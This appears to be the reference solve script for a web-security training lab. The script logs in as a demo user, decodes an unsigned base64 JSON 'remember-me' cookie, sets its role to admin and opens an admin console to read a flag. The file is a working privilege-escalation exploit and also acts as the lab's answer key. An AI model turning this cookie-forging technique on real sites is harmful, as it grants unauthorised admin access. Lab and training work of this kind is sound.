#!/usr/bin/env python3
"""Reference exploit for lab 21 (Remember me).

Usage: python solve.py http://127.0.0.1:<port>

The portal remembers who you are in the `remember-me_user` cookie: base64-encoded JSON with
your id, username and role, which the server decodes and trusts without any signature. We
sign in as the published demo account, decode the cookie, change `role` to `admin`, encode
it again and open the administration console, which shows the flag.
Prints {"main": "FLAG{...}"} and exits 0 on success.
"""
import base64
import http.cookiejar
import json
import re
import sys
import urllib.parse
import urllib.request

COOKIE = "remember-me_user"


def main():
    if len(sys.argv) != 2:
        sys.exit("usage: solve.py BASE_URL")
    base = sys.argv[1].rstrip("/")

    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

    page = opener.open(f"{base}/login/", timeout=10).read().decode()
    token = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', page).group(1)
    body = urllib.parse.urlencode({
        "csrfmiddlewaretoken": token,
        "username": "demo",
        "password": "demo-portal-2026",
    }).encode()
    opener.open(f"{base}/login/", data=body, timeout=10).read()

    value = next(c.value for c in jar if c.name == COOKIE)
    profile = json.loads(base64.b64decode(value + "=" * (-len(value) % 4)))
    profile["role"] = "admin"
    forged = base64.b64encode(json.dumps(profile).encode()).decode()

    request = urllib.request.Request(f"{base}/console/",
                                     headers={"Cookie": f"{COOKIE}={forged}"})
    console = urllib.request.urlopen(request, timeout=10).read().decode()

    match = re.search(r"FLAG\{[0-9a-f]+\}", console)
    if not match:
        sys.exit("no flag on /console/")
    print(json.dumps({"main": match.group(0)}))


if __name__ == "__main__":
    main()
